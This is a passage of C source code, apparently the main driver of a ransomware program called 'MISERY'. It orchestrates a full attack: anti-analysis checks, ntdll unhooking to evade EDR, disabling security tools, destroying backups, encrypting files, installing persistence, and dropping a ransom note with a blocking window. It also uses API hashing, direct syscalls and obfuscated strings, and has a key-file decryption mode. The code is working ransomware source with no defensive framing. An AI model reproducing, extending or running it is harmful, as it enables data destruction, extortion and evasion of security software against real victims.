    g_misery_ctx.bytesEncrypted = stats.bytesProcessed;

    FileOps_DestroyContext(fctx);
    return MiseryPhaseTransition(PHASE_ENCRYPTION, success);
}

static bool ExecutePhasePeristence(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting PERSISTENCE phase...");
    bool success = PersistenceInstallAll();
    return MiseryPhaseTransition(PHASE_PERSISTENCE, success);
}

static bool ExecutePhaseRansomNote(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting RANSOM NOTE phase.");

    /* Drop text note on desktop */
    char note_content[48];
    SeDec(note_content, ms_ransom, sizeof(ms_ransom));

    tSHGetFolderPathA pShGetPath = (tSHGetFolderPathA)(void *)RslrResolve(
        H_MOD_SHELL32, H_FN_SHGETFOLDERPATHA);

    char desktop_path[MAX_PATH];
    if (pShGetPath &&
        pShGetPath(NULL, CSIDL_DESKTOP, NULL, 0, desktop_path) == S_OK) {
        char noteFmt[16];
        SeDec(noteFmt, ms_notefmt, sizeof(ms_notefmt));
        char note_path[MAX_PATH * 2];
        snprintf(note_path, sizeof(note_path), noteFmt, desktop_path);
        SecureZeroMemory(noteFmt, sizeof(noteFmt));
        UtilsDropRansomNote(note_path, note_content);
    }
    SecureZeroMemory(note_content, sizeof(note_content));

    /* Show GUI window — BLOCKING */
    ShowRansomNoteWindow();

    return MiseryPhaseTransition(PHASE_RANSOM_NOTE, true);
}

static bool ExecutePhaseCleanup(void) {
    MiseryLog(MISERY_LOG_INFO, "Starting CLEANUP phase...");
    SyscCleanup();
    RslrCleanup();
    CleanupCrypto();
    return MiseryPhaseTransition(PHASE_CLEANUP, true);
}


int main(int argc, char **argv) {
    DWORD start_time = GetTickCount();

    if (!MiseryInitContext()) {
        puts("[!] Failed to initialize context");
        return 1;
    }

    puts("MISERY");
    MiseryLog(MISERY_LOG_INFO, "Initialization");

    /* Initialize resolver + syscall gate early so both
       encrypt and decrypt paths can use resolved APIs. */
    if (!RslrInit())
        MiseryLog(MISERY_LOG_WARN, "Resolver init failed — API hashing degraded");
    else
        MiseryLog(MISERY_LOG_INFO, "Resolver initialized (ntdll=%p kernel32=%p)",
                  (void *)g_rslr_ntdll, (void *)g_rslr_kernel32);

    if (!SyscInit())
        MiseryLog(MISERY_LOG_WARN, "Syscall init failed — direct syscalls unavailable");
    else
        MiseryLog(MISERY_LOG_INFO, "Syscall gate ready (%s mode)",
                  SyscIsAvailable(H_FN_NTPROTECTVIRTUALMEMORY) ? "indirect" : "direct");

    if (!InitTargetDirs()) {
        MiseryLog(MISERY_LOG_ERROR, "No target directories found!");
        MiseryCleanupContext();
        return 1;
    }

    bool decryptmode = (argc > 1 && strcmp(argv[1], "-d") == 0);

    if (decryptmode) {

        MiseryLog(MISERY_LOG_INFO, "Mode: COMMANDLINE DECRYPT");

        char keyfilePath[MAX_PATH * 2] = {0};
        FILE *kf = OpenKeyFile(keyfilePath, sizeof(keyfilePath));
        if (!kf) {
            MiseryLog(MISERY_LOG_ERROR, "Missing misery.key! Cannot decrypt.");
            MiseryCleanupContext();
            return 1;
        }

        char saltHex[35] = {0};   /* 32 hex + possible \r\n + null */
        char keyHex[67]  = {0};   /* 64 hex + possible \r\n + null */
        if (!fgets(saltHex, sizeof(saltHex), kf)) {
            MiseryLog(MISERY_LOG_ERROR, "Failed to read salt from %s", keyfilePath);
            fclose(kf); MiseryCleanupContext(); return 1;
        }
        saltHex[strcspn(saltHex, "\r\n")] = '\0';

        if (!fgets(keyHex, sizeof(keyHex), kf)) {
            MiseryLog(MISERY_LOG_ERROR, "Failed to read key from %s", keyfilePath);
            fclose(kf); MiseryCleanupContext(); return 1;
        }
        keyHex[strcspn(keyHex, "\r\n")] = '\0';
        fclose(kf);

        MiseryLog(MISERY_LOG_INFO, "Decrypt: Loaded from %s (salt=%s key=%s...)",
                  keyfilePath, saltHex,
                  (strlen(keyHex) > 8) ? (char[]){keyHex[0],keyHex[1],keyHex[2],
                  keyHex[3],keyHex[4],keyHex[5],keyHex[6],keyHex[7],'.','.','.',0}
                  : "???");

        size_t saltLen = strlen(saltHex);
        size_t keyLen  = strlen(keyHex);
        if (saltLen != SALT_SIZE * 2 || keyLen != (size_t)RAW_KEY_SIZE * 2) {
            MiseryLog(MISERY_LOG_ERROR,
                      "Decrypt: Keyfile format invalid (salt=%zu, key=%zu hex chars)",
                      saltLen, keyLen);
            MiseryCleanupContext();
            return 1;
        }

        FILEOPS_STATS stats = {0};
        if (MiseryRunDecrypt(keyHex, &stats)) {
            MiseryLog(MISERY_LOG_INFO,
                      "Decrypt: %lld files decrypted, %lld failed",
                      stats.filesSucceeded, stats.filesFailed);
        } else {
            MiseryLog(MISERY_LOG_ERROR, "Decrypt: Failed — wrong key or corrupt data");
        }

        CleanupCrypto();
        MiseryCleanupContext();
        printf("[+] Done\n");
        return 0;
    }


    MiseryLog(MISERY_LOG_INFO, "Mode: ENCRYPT");

    /* ntdll unhook — encrypt path only (restores clean .text from disk) */
    if (!DefenseUnhookNtdll())
        MiseryLog(MISERY_LOG_WARN, "ntdll unhook failed — EDR hooks may persist");
    else
        MiseryLog(MISERY_LOG_INFO, "ntdll unhook complete — .text restored from disk");

    /* Generate 32 cryptographically secure random bytes */
    BYTE rawKey[RAW_KEY_SIZE] = {0};
    GenerateRawKey(rawKey, RAW_KEY_SIZE);

    /* Log first 8 hex chars for debugging */
    char preview[17];
    for (int i = 0; i < 8; i++) sprintf(preview + i * 2, "%02x", rawKey[i]);
    preview[16] = '\0';
    MiseryLog(MISERY_LOG_INFO, "Generated raw key: %s...", preview);

    /* Initialize crypto with raw key and random salt */
    CleanupCrypto();
    CRYPTO_ERROR cerr = InitCryptoRaw(rawKey, RAW_KEY_SIZE, NULL);
    if (cerr != CRYPTO_SUCCESS) {
        MiseryLog(MISERY_LOG_ERROR, "InitCryptoRaw failed: %s", GetErrorString(cerr));
        SecureZeroMemory(rawKey, sizeof(rawKey));
        MiseryCleanupContext();
        return 1;
    }

    /* Save key file  */
    if (!SaveKeyFile(rawKey, RAW_KEY_SIZE, GetCryptoCtx()->salt)) {
        MiseryLog(MISERY_LOG_ERROR, "CRITICAL: Failed to save key to ANY location!");
    } else {
        MiseryLog(MISERY_LOG_INFO, "Key file saved successfully.");
    }
    SecureZeroMemory(rawKey, sizeof(rawKey));

    /* Execute phases */
    if (!ExecutePhaseAntiAnalysis())
        MiseryLog(MISERY_LOG_WARN, "Anti-analysis failed, continuing...");

    ExecutePhaseDefensePatching();
    ExecutePhaseSecurityDisable();
    ExecutePhaseBackupDestroy();

    if (!ExecutePhaseEncryption()) {
        MiseryLog(MISERY_LOG_ERROR, "Encryption phase failed!");
        MiseryCleanupContext();
        return 1;
    }

    ExecutePhasePeristence();
    ExecutePhaseRansomNote();
    ExecutePhaseCleanup();

    g_misery_ctx.executionTimeMs = GetTickCount() - start_time;

    MiseryLog(MISERY_LOG_INFO, "EXECUTION COMPLETE");
    MiseryReportStats();
    MiseryCleanupContext();

    MiseryLog(MISERY_LOG_INFO, "Total time: %lu ms", g_misery_ctx.executionTimeMs);
    puts("[+] Done");
    return 0;
}
